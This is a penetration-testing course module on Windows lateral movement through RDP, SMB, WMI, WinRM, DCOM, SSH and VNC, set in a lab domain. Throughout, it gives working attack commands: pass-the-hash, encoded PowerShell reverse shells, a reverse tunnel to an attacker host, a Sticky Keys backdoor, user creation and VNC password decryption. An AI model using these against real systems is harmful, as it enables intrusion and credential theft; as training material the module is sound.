# Windows Lateral Movement
Lateral movement is the set of techniques for hopping between systems in a network after you've already gained an initial foothold. The goal: reach systems you couldn't touch before, escalate privileges, grab credentials, and get closer to whatever asset you're after. Every credential type you can think of — passwords, NTLM hashes, Kerberos tickets, SSH keys, session cookies — can serve as your ticket to the next box.
There are two broad categories.
**Direct lateral movement** means you have network access to the target and can reach it from your current position. You run PsExec from SRV01, get a shell on SRV02. Straightforward.
**Indirect lateral movement** is what happens when a firewall or network segmentation blocks you from reaching SRV02 directly. Instead, you compromise an intermediary — say the WSUS server — and inject a malicious update. When SRV02 pulls that update, your code executes. You never had to touch SRV02 directly.
---
## MITRE ATT&CK — Lateral Movement Techniques
The ATT&CK framework catalogs lateral movement under T1021 and related technique IDs. Here's the reference table:
| ID | Name | Description |
| --- | --- | --- |
| T1021 | Remote Services | Using legitimate remote services (RDP, SMB, SSH) to move through a network |
| T1021.001 | Remote Desktop Protocol | Interactive GUI access to a remote system |
| T1021.002 | SMB/Windows Admin Shares | Accessing files and executing commands over SMB |
| T1021.003 | DCOM | Interacting with remote software components via Distributed COM |
| T1021.004 | SSH | Secure Shell for remote command execution |
| T1021.005 | VNC | Remote graphical control of systems |
| T1077 | Windows Admin Shares | Abusing `ADMIN$`, `C$`, `IPC$` for lateral movement |
| T1080 | Taint Shared Content | Modifying shared files to execute malicious code |
| T1105 | Ingress Tool Transfer | Moving tools or payloads onto target systems |
| T1210 | Exploitation of Remote Services | Exploiting vulnerabilities in remote services |
| T1550 | Use Alternate Auth Material | PtH, PtT — using stolen hashes, keys, or tokens |
| T1563 | Remote Service Session Hijacking | Hijacking existing remote sessions |
| T1569.002 | Service Execution | Executing commands through system services |
| T1570 | Lateral Tool Transfer | Moving tools between systems within the network |
---
## Lab Topology
The lab simulates a segmented corporate network. Three network segments separated by a Layer 3 switch. Not all servers are reachable from every segment — that's the point. Some techniques work only when you've already pivoted into the right subnet.
![Network diagram of the lab showing attack host, layered subnets, WSUS, SCCM and file servers](../images/m05_001.png)
Lab topology — the segmented network the lateral movement techniques traverse
| Host | IP | Notes |
| --- | --- | --- |
| SRV01 | 10.129.229.244 / 172.20.0.51 | Dual-homed, initial access point |
| SRV02 | 172.20.0.52 | Internal only, target for lateral movement |
| DC01 | 172.20.0.10 | Domain Controller |
| WSUS | 172.20.0.x | Windows Server Update Services |
Key credentials used throughout the module:
| User | Credential | Domain |
| --- | --- | --- |
| helen | `RedRiot88` | inlanefreight.local |
| frewdy | `Kiosko093` | inlanefreight.local |
| leonvqz | NTLM: `32323DS033D176ABAAF6BEAA0AA681400` | inlanefreight.local |
| ambioris | `Ward@do9049` | inlanefreight.local |
| josias | `Jonny25` | inlanefreight.local (Distributed COM Users) |
| filiplain | `Password1` | inlanefreight.local (WSUS admin) |
---
## Remote Desktop Protocol (RDP)
RDP is probably the most commonly encountered remote access protocol in Windows environments. TCP port `3389` by default, though admins change it. Gives you full graphical desktop access.
### RDP Rights
To RDP into a machine, you need membership in one of:
- **Administrators** group (local or domain)
- **Remote Desktop Users** group
Remote Desktop must be enabled on the target, and Network Level Authentication (NLA) settings determine whether you need to authenticate before seeing the login screen.
### RDP Enumeration
Scan for port 3389 and validate credentials with NetExec:
```bash
# Port scan
nmap -p 3389 <TARGET_IP> -sCV -Pn

# Credential check with NetExec
netexec rdp <TARGET_IP> -u <USER> -p <PASSWORD> -d <DOMAIN>
```
Lab example:
```bash
netexec rdp 10.129.229.244 -u helen -p 'RedRiot88' -d inlanefreight.local

RDP     10.129.229.244  3389   SRV01    [+] inlanefreight.local\helen:RedRiot88 (Pwn3d!)
```
The `(Pwn3d!)` flag means the user has admin rights and can RDP in.
### RDP from Windows
Built-in client: `mstsc.exe`. Run it, type the IP, enter credentials. Nothing complicated. You can also launch it from command line:
```powershell
mstsc /v:<TARGET_IP>
```
### RDP from Linux (xfreerdp)
`xfreerdp` is the go-to on Linux. The full command with low-latency optimizations:
```bash
xfreerdp /u:<USER> /p:'<PASSWORD>' /d:<DOMAIN> /v:<TARGET_IP> /dynamic-resolution /drive:.,linux
```
Lab example:
```bash
xfreerdp /u:Helen /p:'RedRiot88' /d:inlanefreight.local /v:10.129.229.244 /dynamic-resolution /drive:.,linux
```
The `/drive:.,linux` flag maps your current Linux directory as a shared drive inside the RDP session — handy for transferring tools.
For slow connections, add compression and reduce visual quality:
```bash
xfreerdp /u:Helen /p:'RedRiot88' /d:inlanefreight.local /v:10.129.229.244 \
  /dynamic-resolution +compression /compression-level:2 \
  -decorations -wallpaper -fonts -aero
```
### Restricted Admin Mode
Restricted Admin Mode changes how RDP handles credentials. Normally, when you RDP into a box, your credentials get cached on the remote system. Restricted Admin prevents this — your creds never leave the client machine. The trade-off: you can't access network resources from the RDP session because the remote system doesn't have your credentials to pass along.
Restricted Admin must be enabled on the target. Check via registry:
```powershell
reg query "HKLM\System\CurrentControlSet\Control\Lsa" /v DisableRestrictedAdmin
```
If the key doesn't exist or the value is `0x1`, you need to set it:
```powershell
reg add "HKLM\System\CurrentControlSet\Control\Lsa" /v DisableRestrictedAdmin /t REG_DWORD /d 0 /f
```
Once enabled, connect with:
```bash
mstsc /restrictedAdmin
```
From the attacker's perspective, Restricted Admin Mode is useful because it enables Pass the Hash over RDP — you don't need the plaintext password.
### Pass the Hash over RDP
With Restricted Admin Mode enabled on the target, you can RDP in using only an NTLM hash. `xfreerdp` supports this with the `/pth` flag:
```bash
xfreerdp /u:<USER> /pth:<NTLM_HASH> /d:<DOMAIN> /v:<TARGET_IP> /dynamic-resolution
```
Lab example:
```bash
xfreerdp /u:leonvqz /pth:32323DS033D176ABAAF6BEAA0AA681400 \
  /d:inlanefreight.local /v:10.129.229.244 /dynamic-resolution
```
### Pass the Ticket over RDP
If you have a Kerberos ticket (TGT or service ticket), you can inject it with [Rubeus](https://github.com/GhostPack/Rubeus) and then RDP with Restricted Admin Mode. This avoids needing a password or hash entirely.
```powershell
# Import the ticket
.\Rubeus.exe asktgt /user:<USER> /rc4:<NTLM_HASH> /ptt

# Then RDP with restricted admin
mstsc /restrictedAdmin
```
The `/ptt` flag imports the ticket into the current session. Once it's loaded, `mstsc /restrictedAdmin` will authenticate using that ticket.
### SharpRDP — Non-Graphical RDP Execution
Sometimes you don't want a full graphical session. [SharpRDP](https://github.com/0xthirteen/SharpRDP) lets you execute commands over RDP without actually rendering a desktop. It works by sending keystrokes to a hidden session.
```powershell
.\SharpRDP.exe computername=<TARGET> command="<COMMAND>" username=<DOMAIN\USER> password=<PASSWORD>
```
SharpRDP types the command into the Run dialog (`Win+R`) of the remote session. After execution, it runs `CleanRunMRU` to wipe the MRU (Most Recently Used) list so the command doesn't show up in the Run history.
> SharpRDP is useful when you want command execution over RDP but don't need (or can't have) a visible desktop session. It shows up as a standard RDP connection in logs.
### Pivoting with Chisel
When the target is on an internal subnet you can't reach directly, set up a SOCKS proxy with [Chisel](https://github.com/jpillora/chisel) through a compromised dual-homed host.
On your attack box, start the Chisel server:
```bash
chisel server --reverse --port 8000 --socks5
```
On the compromised host (SRV01), run the client:
```powershell
.\chisel.exe client <ATTACKER_IP>:8000 R:socks
```
This creates a SOCKS5 proxy on `127.0.0.1:1080` on your attack machine. Then you can proxy traffic through it:
```bash
proxychains4 -q xfreerdp /u:helen /p:'RedRiot88' /d:inlanefreight.local /v:172.20.0.52
```
Your `/etc/proxychains4.conf` needs `socks5 127.0.0.1 1080` at the bottom.
---
## SMB — Server Message Block
SMB is the backbone of Windows file sharing and a major lateral movement vector. Port `445`. When you execute code over SMB, you're typically interacting with named pipes on the remote system — `svcctl` (service control), `atsvc` (task scheduler), or `winreg` (remote registry).
### SMB Rights
Remote code execution over SMB requires:
- Membership in **Administrators** group (local or domain)
- Write access to `ADMIN$` or `C$` shares
- SMB signing can complicate relay attacks but doesn't block direct authentication
UAC complicates things for non-domain-joined admin accounts. The `LocalAccountTokenFilterPolicy` registry key determines whether local admin accounts (other than the built-in RID 500 Administrator) can get a full admin token over the network. By default, they can't.
### Enumeration
```bash
# Port scan
nmap -p 445 <TARGET_IP> -sCV -Pn

# Credential check
netexec smb <TARGET_IP> -u <USER> -p <PASSWORD> -d <DOMAIN>
```
Lab example:
```bash
netexec smb 10.129.229.244 -u helen -p 'RedRiot88' -d inlanefreight.local

SMB   10.129.229.244  445  SRV01  [+] inlanefreight.local\helen:RedRiot88 (Pwn3d!)
```
### PsExec (Windows — Sysinternals)
The original PsExec from Sysinternals. It copies a service binary to the `ADMIN$` share, creates and starts a service via the `svcctl` named pipe, and gives you a shell. The `-s` flag runs as SYSTEM.
```powershell
# Run as SYSTEM on a remote host
PsExec64.exe \\<TARGET> -u <DOMAIN>\<USER> -p <PASSWORD> -s cmd.exe

# Execute a specific command
PsExec64.exe \\<TARGET> -u <DOMAIN>\<USER> -p <PASSWORD> -s -d cmd.exe /c "<COMMAND>"
```
Lab example — getting a SYSTEM shell on SRV02 from SRV01:
```powershell
PsExec64.exe \\172.20.0.52 -u inlanefreight.local\helen -p RedRiot88 -s cmd.exe
```
Flags worth knowing:
| Flag | Effect |
| --- | --- |
| `-s` | Run as SYSTEM |
| `-d` | Don't wait for process to finish (return immediately) |
| `-accepteula` | Suppress the EULA popup |
| `-i` | Run interactively (show UI on remote desktop) |
### SharpNoPSExec — Service Hijacking
[SharpNoPSExec](https://github.com/juliourena/SharpNoPSExec) takes a different approach. Instead of creating a new service, it looks for existing services that are stopped and hijacks them. It modifies the service binary path to your payload, starts the service, then restores the original path.
```powershell
.\SharpNoPSExec.exe --target=<TARGET_IP> --payload="cmd.exe /c <COMMAND>" --username=<USER> --password=<PASSWORD> --domain=<DOMAIN>
```
Lab example:
```powershell
.\SharpNoPSExec.exe --target=172.20.0.52 --payload="cmd.exe /c net user testuser Password123! /add" --username=helen --password=RedRiot88 --domain=inlanefreight.local
```
This is stealthier than standard PsExec because it doesn't drop a new binary or create a new service. It piggybacks on an existing one.
### NimExec — Fileless Execution
[NimExec](https://github.com/frkngksl/NimExec) is a fileless alternative. It crafts raw RPC packets over the MS-SCMR (Service Control Manager Remote) protocol to create and start a service without writing any file to disk. The service binary path is set directly to your command.
```powershell
.\NimExec.exe <TARGET_IP> <USER> <PASSWORD> <DOMAIN> "cmd.exe /c <COMMAND>"
```
No binary uploaded. No artifacts on the target filesystem. The service gets created, executes, and gets deleted — all through raw RPC.
### IFEO Debugger Hijack (Reg.exe)
Image File Execution Options (IFEO) is a registry key that lets you attach a debugger to any executable. When the target exe launches, Windows runs the debugger instead. You can abuse this for lateral movement by pointing a commonly-run executable at your payload.
```powershell
# Set the debugger for sethc.exe (Sticky Keys) on a remote host
reg add "\\<TARGET>\HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\sethc.exe" /v Debugger /t REG_SZ /d "cmd.exe" /f
```
Now when someone presses Shift 5 times on that machine's login screen, they get `cmd.exe` as SYSTEM instead of Sticky Keys. This is an old trick but still works on systems that haven't locked down their registry.
### psexec.py (Impacket — Linux)
[Impacket's](https://github.com/fortra/impacket) `psexec.py` behaves similarly to Sysinternals PsExec. It uploads a service executable to `ADMIN$`, creates a service, starts it, and communicates over named pipes.
```bash
# With password
psexec.py <DOMAIN>/<USER>:'<PASSWORD>'@<TARGET_IP>

# With NTLM hash (Pass the Hash)
psexec.py <DOMAIN>/<USER>@<TARGET_IP> -hashes :<NTLM_HASH>
```
Lab example through Chisel proxy:
```bash
proxychains4 -q psexec.py inlanefreight.local/helen:'RedRiot88'@172.20.0.52
```
You land as `nt authority\system`.
### smbexec.py
Similar to `psexec.py` but doesn't upload a binary. Instead, it creates a service that runs `cmd.exe /Q /c` with your command, redirects output to a file on `ADMIN$`, reads the output, deletes it. Slightly stealthier.
```bash
smbexec.py <DOMAIN>/<USER>:'<PASSWORD>'@<TARGET_IP>
```
### services.py
Impacket's `services.py` gives you direct control over the Service Control Manager. You can create, modify, start, stop, and delete services.
```bash
# Create a service
services.py <DOMAIN>/<USER>:'<PASSWORD>'@<TARGET_IP> create -name <SVC_NAME> -display <DISPLAY_NAME> -path "cmd.exe /c <COMMAND>"

# Start it
services.py <DOMAIN>/<USER>:'<PASSWORD>'@<TARGET_IP> start -name <SVC_NAME>

# Delete when done
services.py <DOMAIN>/<USER>:'<PASSWORD>'@<TARGET_IP> delete -name <SVC_NAME>
```
The full lifecycle: `create` → `start` → `delete`. Don't leave services behind.
### atexec.py
`atexec.py` uses the Windows Task Scheduler (`atsvc` named pipe) instead of the Service Control Manager. It creates a scheduled task, runs your command, captures output, and deletes the task.
```bash
atexec.py <DOMAIN>/<USER>:'<PASSWORD>'@<TARGET_IP> "<COMMAND>"
```
Lab example:
```bash
proxychains4 -q atexec.py inlanefreight.local/helen:'RedRiot88'@172.20.0.52 "whoami"

[*] Creating task \xxxxxxxx
[*] Running task \xxxxxxxx
[*] Deleting task \xxxxxxxx
inlanefreight\helen
```
---
## WMI — Windows Management Instrumentation
WMI is built into every Windows system. It's designed for system management — querying hardware info, running processes, managing services. From a lateral movement perspective, it lets you execute commands remotely over DCOM (port 135 + dynamic high ports).
### WMI Rights
Remote WMI execution requires:
- Membership in **Administrators** group, OR
- Membership in the **Distributed COM Users** group AND appropriate WMI namespace permissions
### Enumeration
```bash
# Scan for WMI ports
nmap -p 135,49152-65535 <TARGET_IP> -sCV -Pn

# Credential check
netexec wmi <TARGET_IP> -u <USER> -p <PASSWORD> -d <DOMAIN>
```
### WMI from Windows
#### WMIC (deprecated but still works)
```powershell
# Execute a process on a remote host
wmic /node:<TARGET> /user:<DOMAIN>\<USER> /password:<PASSWORD> process call create "cmd.exe /c <COMMAND>"
```
#### PowerShell — Invoke-WmiMethod
```powershell
# Create a process on a remote host
Invoke-WmiMethod -Class Win32_Process -Name Create -ArgumentList "cmd.exe /c <COMMAND>" -ComputerName <TARGET> -Credential (Get-Credential)
```
Or without the credential prompt by building the credential object:
```powershell
$username = "<DOMAIN>\<USER>"
$password = ConvertTo-SecureString "<PASSWORD>" -AsPlainText -Force
$cred = New-Object System.Management.Automation.PSCredential($username, $password)

Invoke-WmiMethod -Class Win32_Process -Name Create -ArgumentList "cmd.exe /c whoami > C:\output.txt" -ComputerName <TARGET> -Credential $cred
```
WMI command execution is blind by default — you don't see output. You need to redirect output to a file and then read that file over SMB, or use a tool like `wmiexec.py` that handles this for you.
### wmiexec.py (Impacket — Linux)
`wmiexec.py` provides a semi-interactive shell over WMI. It executes commands via WMI, writes output to `ADMIN$`, and reads it back over SMB.
```bash
# With password
wmiexec.py <DOMAIN>/<USER>:'<PASSWORD>'@<TARGET_IP>

# With NTLM hash
wmiexec.py <DOMAIN>/<USER>@<TARGET_IP> -hashes :<NTLM_HASH>
```
The `-nooutput` flag skips reading the output — useful when port 445 is blocked and you just want fire-and-forget command execution:
```bash
wmiexec.py <DOMAIN>/<USER>:'<PASSWORD>'@<TARGET_IP> -nooutput "<COMMAND>"
```
### NetExec — WMI Execution
```bash
# Execute a command via WMI
netexec wmi <TARGET_IP> -u <USER> -p <PASSWORD> -d <DOMAIN> -x "<COMMAND>"
```
Lab example:
```bash
netexec wmi 10.129.229.244 -u helen -p 'RedRiot88' -d inlanefreight.local -x "whoami"

WMI   10.129.229.244    SRV01  [+] inlanefreight.local\helen:RedRiot88 (Pwn3d!)
WMI   10.129.229.244    SRV01  inlanefreight\helen
```
---
## WinRM — Windows Remote Management
WinRM is Microsoft's implementation of the WS-Management protocol. Port `5985` (HTTP) or `5986` (HTTPS). It's the protocol behind `Enter-PSSession`, `Invoke-Command`, and all PowerShell remoting. If you're doing AD pentesting, you'll use WinRM constantly.
### WinRM Rights
To connect via WinRM, you need:
- Membership in **Remote Management Users** group, OR
- Membership in **Administrators** group
WinRM must be enabled on the target. It's enabled by default on Server 2012+ but not on desktop Windows.
### Enumeration
```bash
# Scan for WinRM
nmap -p 5985,5986 <TARGET_IP> -sCV -Pn

# Credential check with NetExec
netexec winrm <TARGET_IP> -u <USER> -p <PASSWORD> -d <DOMAIN>
```
Lab example:
```bash
netexec winrm 10.129.229.244 -u frewdy -p 'Kiosko093' -d inlanefreight.local

WINRM   10.129.229.244  5985  SRV01  [+] inlanefreight.local\frewdy:Kiosko093 (Pwn3d!)
```
### WinRM from Windows
#### Enter-PSSession — Interactive Shell
```powershell
# Interactive remote session
Enter-PSSession -ComputerName <TARGET> -Credential <DOMAIN>\<USER>
```
Lab example:
```powershell
Enter-PSSession -ComputerName SRV02 -Credential inlanefreight.local\helen
```
You'll get a prompt like `[SRV02]: PS C:\Users\helen\Documents>`.
#### Invoke-Command — Run Commands Without a Full Session
```powershell
# Single command
Invoke-Command -ComputerName <TARGET> -Credential <DOMAIN>\<USER> -ScriptBlock { <COMMAND> }

# Run a script
Invoke-Command -ComputerName <TARGET> -Credential <DOMAIN>\<USER> -FilePath C:\path\to\script.ps1
```
#### winrs — Lightweight Alternative
```powershell
winrs -r:<TARGET> -u:<DOMAIN>\<USER> -p:<PASSWORD> "<COMMAND>"
```
`winrs` doesn't load a full PowerShell environment. It's faster for quick command execution.
### File Transfers over WinRM
PowerShell remoting lets you copy files to and from remote sessions:
```powershell
# Create a session
$session = New-PSSession -ComputerName <TARGET> -Credential <DOMAIN>\<USER>

# Copy TO the remote machine
Copy-Item -Path "C:\local\file.exe" -Destination "C:\remote\path\" -ToSession $session

# Copy FROM the remote machine
Copy-Item -Path "C:\remote\path\file.txt" -Destination "C:\local\" -FromSession $session
```
### Pass the Ticket for WinRM
Inject a Kerberos ticket with Rubeus, then use WinRM without supplying credentials:
```powershell
# Request and inject a TGT
.\Rubeus.exe asktgt /user:<USER> /rc4:<NTLM_HASH> /ptt

# Now WinRM works without -Credential
Enter-PSSession -ComputerName <TARGET_FQDN>
```
You must use the FQDN — Kerberos doesn't work with IP addresses. If you get a TrustedHosts error, either add the target or set a wildcard:
```powershell
Set-Item WSMan:\localhost\client\trustedhosts -value * -Force
```
### Just Enough Administration (JEA)
JEA is a PowerShell security feature that restricts what commands a user can run in a remote session. An admin creates a role capability file defining allowed cmdlets, and a session configuration that maps users to roles. When a user connects to a JEA endpoint, they can only run what's been explicitly whitelisted.
From a pentesting angle, JEA endpoints are worth investigating. Misconfigurations in role capabilities can expose more functionality than intended. Check these resources for abuse techniques:
- [Just Too Much Administration — Breaking JEA, PowerShell's New Security Barrier](https://www.youracclaim.com/org/nettitude/badge/just-too-much-administration)
- [Breaking The Microsoft JEA Technology To Hack A System](https://conference.hitb.org/hitbsecconf2021sin/session/breaking-the-microsoft-jea-technology-to-hack-a-system/)
### NetExec — WinRM Command Execution
```bash
# Execute CMD command
netexec winrm <TARGET_IP> -u <USER> -p <PASSWORD> -x "<CMD_COMMAND>"

# Execute PowerShell command
netexec winrm <TARGET_IP> -u <USER> -p <PASSWORD> -X "<PS_COMMAND>"
```
Lowercase `-x` for cmd. Uppercase `-X` for PowerShell.
Lab example:
```bash
netexec winrm 10.129.229.244 -u frewdy -p Kiosko093 -x "ipconfig"
```
If cmd fails with "no Invoke rights," NetExec automatically falls back to PowerShell.
### Evil-WinRM (Linux)
[Evil-WinRM](https://github.com/Hackplayers/evil-winrm) is a Ruby tool purpose-built for pentesting over WinRM. It gives you an interactive PowerShell session with extra features: built-in upload/download, DLL loading, Donut payload loading, AMSI bypass.
#### Installation
```bash
sudo apt-get install ruby
sudo gem install evil-winrm
```
#### Basic Connection
```bash
# With password
evil-winrm -i <TARGET_IP> -u '<DOMAIN>\<USER>' -p <PASSWORD>

# With hash (PtH)
evil-winrm -i <TARGET_IP> -u '<DOMAIN>\<USER>' -H <NTLM_HASH>
```
Lab example:
```bash
evil-winrm -i 10.129.229.244 -u 'inlanefreight.local\frewdy' -p Kiosko093

*Evil-WinRM* PS C:\Users\frewdy\Documents> hostname;whoami
SRV01
inlanefreight\frewdy
```
#### Loading PowerShell Scripts
Use the `-s` flag to specify a directory containing scripts. Once connected, type the script filename to import it:
```bash
evil-winrm -i 10.129.229.244 -u 'inlanefreight.local\frewdy' -p Kiosko093 -s '/home/kali/tools/'
```

```powershell
*Evil-WinRM* PS C:\Users\frewdy\Documents> PowerView.ps1
*Evil-WinRM* PS C:\Users\frewdy\Documents> Get-DomainUser -Identity helen
```
After importing, the `menu` command shows all available cmdlets including those from the loaded script.
#### Built-in Features
| Feature | Description |
| --- | --- |
| Dll-Loader | Load a DLL into the remote process |
| Donut-Loader | Load Donut shellcode payloads |
| Invoke-Binary | Execute .NET binaries in memory |
| Bypass-4MSI | Attempt to bypass AMSI |
| upload / download | File transfer |
### PowerShell Web Access (PSWA)
Some environments run PowerShell Web Access — a web-based PowerShell console accessible through a browser. Default path: `/pswa` on port 80 or 443. It's a full PowerShell session through an HTTPS page.
Authentication requires valid credentials with permissions on the target system. Members of the **Remote Management Users** group or local **Administrators** can connect.
One thing to know about PSWA: it retrieves output line-by-line over the network. For large files, this is painfully slow. Convert to Base64 first:
```powershell
[Convert]::ToBase64String([System.IO.File]::ReadAllBytes("C:\Windows\System32\drivers\etc\hosts"))
```
Copy the Base64 string, decode it locally:
```bash
cat hosts_base64.txt | base64 -d > hosts
```
If you try to run tools like PowerView through PSWA and get `DirectoryServicesCOMException` errors, you need to pass explicit credentials:
```powershell
$username = "INLANEFREIGHT\Helen"
$password = "RedRiot88"
$securePassword = ConvertTo-SecureString $password -AsPlainText -Force
$credential = New-Object System.Management.Automation.PSCredential($username, $securePassword)

Get-DomainUser -Credential $credential -FindOne
```
---
## DCOM — Distributed Component Object Model
DCOM extends COM to work across the network. It uses port `135` for the initial RPC endpoint mapper connection and dynamic ports in the `49152-65535` range for the actual communication. Each DCOM object has a few key identifiers stored in the registry:
- **CLSID** (Class Identifier) — a unique GUID for a COM class. Points to the implementation DLL (`InProcServer32`) or EXE (`LocalServer32`).
- **ProgID** (Programmatic Identifier) — an optional human-readable name for the class. Not always present, not guaranteed unique.
- **AppID** (Application Identifier) — configuration for one or more COM objects in the same executable, including launch and access permissions.
### DCOM Rights
Remote DCOM execution requires:
- Membership in **Distributed COM Users** group or **Administrators**
- Local and network access rights
- DCOM permissions managed via `DCOMCNFG`, Group Policy, or the registry
### Enumeration
```bash
# Scan for DCOM ports
nmap -p 135,49152-65535 <TARGET_IP> -sCV -Pn
```
If port 135 is open and you see multiple high ports with `msrpc`, DCOM is likely available.
### MMC20.Application
The `MMC20.Application` object lets you interact with Microsoft Management Console remotely. You can call `ExecuteShellCommand` through it to run arbitrary commands. It has a ProgID, so you can instantiate it by name.
First, set up a listener on your attack box:
```bash
nc -lnvp 8001
```
On the compromised Windows host, create an instance of the COM object on the remote target:
```powershell
$mmc = [activator]::CreateInstance([type]::GetTypeFromProgID("MMC20.Application", "<TARGET_IP>"))
```
Then call `ExecuteShellCommand` with your payload. The method signature is: `Command, Directory, Parameters, WindowState`.
```powershell
$mmc.Document.ActiveView.ExecuteShellCommand("powershell.exe", $null, "-e <BASE64_PAYLOAD>", 0)
```
Lab example:
```powershell
$mmc = [activator]::CreateInstance([type]::GetTypeFromProgID("MMC20.Application", "172.20.0.52"))
$mmc.Document.ActiveView.ExecuteShellCommand("powershell.exe", $null, "-e JABjAGwAaQBlAG...SNIP...AbwBzAGUAKAApAA==", 0)
```
You'll catch a reverse shell as the user who instantiated the object. The fact that `mmc.exe` is spawning a PowerShell process over COM is unusual behavior and will likely trigger alerts in any environment with mature detection.
### ShellWindows & ShellBrowserWindow
These two objects interact with Windows Explorer instances. `ShellWindows` enumerates and controls open Explorer windows. `ShellBrowserWindow` provides control over browser windows within Explorer.
Neither has a ProgID, so you have to use the CLSID directly. Find it from the registry:
```powershell
# Find ShellWindows CLSID
Get-ChildItem -Path 'HKLM:\SOFTWARE\Classes\CLSID' | ForEach-Object {
  Get-ItemProperty -Path $_.PSPath | Where-Object { $_.'(default)' -eq 'ShellWindows' } |
  Select-Object -ExpandProperty PSChildName
}

# Result: {9BA05972-F6A8-11CF-A442-00A0C90A8F39}
```
Instantiate via CLSID:
```powershell
# ShellBrowserWindow
$shell = [activator]::CreateInstance([type]::GetTypeFromCLSID("C08AFD90-F2A1-11D1-8455-00A0C91F3880", "<TARGET>"))

# ShellWindows
$shell = [activator]::CreateInstance([type]::GetTypeFromCLSID("9BA05972-F6A8-11CF-A442-00A0C90A8F39", "<TARGET_IP>"))
```
Execute commands through the `ShellExecute` method:
```powershell
$shell[0].Document.Application.ShellExecute("cmd.exe", "/c powershell -e <BASE64_PAYLOAD>", "C:\Windows\System32", $null, 0)
```
> These objects require specific Explorer components to be present on the target. Not every server has them — the lab environment notably doesn't support this technique.
### dcomexec.py (Impacket — Linux)
[`dcomexec.py`](https://github.com/fortra/impacket/blob/master/examples/dcomexec.py) provides DCOM-based code execution from Linux. It works similarly to `wmiexec.py` but uses DCOM endpoints. TCP 445 is needed for output retrieval (via `ADMIN$`).
```bash
# Using MMC20 object
dcomexec.py -object MMC20 <DOMAIN>/<USER>:'<PASSWORD>'@<TARGET_IP> "<COMMAND>"

# Supported objects: MMC20, ShellWindows, ShellBrowserWindow
```
Lab example with reverse shell:
```bash
proxychains4 -q python3 dcomexec.py -object MMC20 \
  INLANEFREIGHT/Josias:'Jonny25'@172.20.0.52 \
  "powershell -e JABjAGwAaQBlAG...SNIP...AbwBzAGUAKAApAA==" \
  -silentcommand
```
The `-silentcommand` flag suppresses the semi-interactive shell. Use `-no-output` if port 445 is blocked — it disables output retrieval entirely.
---
## SSH — Secure Shell
SSH on Windows is unusual but not unheard of. Some admins install OpenSSH for scripted management or because they prefer it to WinRM. When you find port 22 open on a Windows box, it's an opportunity most people overlook.
### SSH Rights
By default, the OpenSSH server on Windows allows all user accounts to connect. No special group membership required. This makes it extremely attractive for lateral movement — any valid domain credential works.
### Enumeration
```bash
# Port scan
nmap -p 22 <TARGET_IP> -sCV -Pn

# Credential check
netexec ssh <TARGET_IP> -u <USER> -p <PASSWORD>
```
Lab example:
```bash
netexec ssh 10.129.229.244 -u ambioris -p 'Ward@do9049'

SSH   10.129.229.244  22  10.129.229.244  [+] ambioris:Ward@do9049  Windows - Shell access!
```
### Lateral Movement via SSH
Standard SSH connection — works from both Linux and Windows:
```bash
ssh <USER>@<TARGET_IP>
```
Lab example from Linux:
```bash
ssh ambioris@10.129.229.244

Microsoft Windows [Version 10.0.17763.2628]
(c) 2018 Microsoft Corporation. All rights reserved.

inlanefreight\ambioris@SRV01 C:\Users\ambioris>
```
From Windows to Windows:
```powershell
PS C:\Tools> ssh ambioris@srv01
```
First connection prompts to accept the host key. After that, you get a Windows command shell through SSH.
### Private Key Authentication
If you find a private key on a compromised system, you can use it to authenticate as the key's owner without knowing their password:
```powershell
ssh -i <PATH_TO_KEY> -l <USER>@<DOMAIN> -p 22 <TARGET>
```
Lab example — using Helen's private key found on SRV01:
```powershell
ssh -i C:\helen_id_rsa -l helen@inlanefreight.local -p 22 SRV01
```
If you get an "UNPROTECTED PRIVATE KEY FILE" error, the permissions are too open. On Windows, the fix is to copy the key to a directory your user owns (the inheritance changes permissions automatically):
```powershell
# Check current permissions
icacls C:\helen_id_rsa
# Output shows BUILTIN\Users:(I)(RX) — too permissive

# Copy to your user directory
copy C:\helen_id_rsa C:\Users\Ambioris\

# Verify — BUILTIN\Users should be gone
icacls C:\Users\Ambioris\helen_id_rsa
```
One limitation: private key auth only gives you local access. You can't perform network-based authentication (accessing shares, querying AD) from an SSH session authenticated with a key, because no password or ticket was ever provided.
---
## VNC & Remote Management Tools
AnyDesk, TeamViewer, VNC — these remote desktop tools exist in a lot of corporate environments. They're meant for IT support and remote admin, but from an attacker's perspective they're just another avenue for lateral movement. MITRE tracks this under T1219 (Remote Access Software) and T1021.005 (VNC).
### VNC (Virtual Network Computing)
VNC uses the Remote Frame Buffer (RFB) protocol. Default port: `5900`. It transmits keyboard and mouse input to the remote machine and sends back screen updates. Unlike RDP, VNC can only capture the console session — you see what's physically displayed on the machine.
### TightVNC from Windows
Check if VNC is running on the target:
![TightVNC connection dialog with remote host srv02 entered](../images/m05_008.png)
Connecting to an existing TightVNC service — note that only the console session is captured
```powershell
Test-NetConnection -ComputerName <TARGET> -Port 5900
```
VNC passwords are often stored in the registry. If you have admin access to a machine with TightVNC installed, grab the password from the registry. Use the [PasswordDecrypts](https://github.com/securesean/PasswordDecrypts) repository as a reference for which registry keys different VNC software stores credentials in:
```powershell
reg query HKLM\SOFTWARE\TightVNC\Server /s
```
Look for the `Password` value. It's stored as a DES-encrypted hex string:
```bash
# Lab output
Password    REG_BINARY    816ECB5CE758EAAA
```
Decrypt it using the known DES key (`e84ad660c4721ae0` — it's the same for every TightVNC installation):
```bash
echo -n 816ECB5CE758EAAA | xxd -r -p | openssl enc -des-cbc --nopad --nosalt -K e84ad660c4721ae0 -iv 0000000000000000 -d | hexdump -Cv

00000000  56 4e 43 50 61 33 22 11    |VNCFake1|
```
Password: `VNCFake1`. Admins often reuse VNC passwords across machines, so one registry read can give you access to multiple systems.
Open TightVNC Viewer, point it at the target, enter the password.
### TightVNC from Linux
```bash
# Install
sudo apt-get install xtightvncviewer

# Connect (pipe password to avoid interactive prompt)
echo VNCFake1 | proxychains4 -q vncviewer 172.20.0.52 -autopass
```
For slow connections, add quality and compression flags:
```bash
echo VNCFake1 | proxychains4 -q vncviewer 172.20.0.52 -autopass \
  -quality 0 -nojpeg -compresslevel 1 -encodings "tight hextile" -bgr233
```
Press `F8` in the VNC session for a context menu with options like toggling fullscreen and sending special key combinations.
### MeshCentral & Other Remote Management Tools
[MeshCentral](https://github.com/Ylianst/MeshCentral) is an open-source remote management platform. It uses an agent installed on managed devices that phones home on port `443`. If you find credentials for a MeshCentral instance, you get remote desktop, terminal access, and file transfer to every managed device.
Enumeration — scan for port 443 and look for the MeshCentral login page:
```bash
nmap -p 443 <TARGET_IP> -sC -sV
```
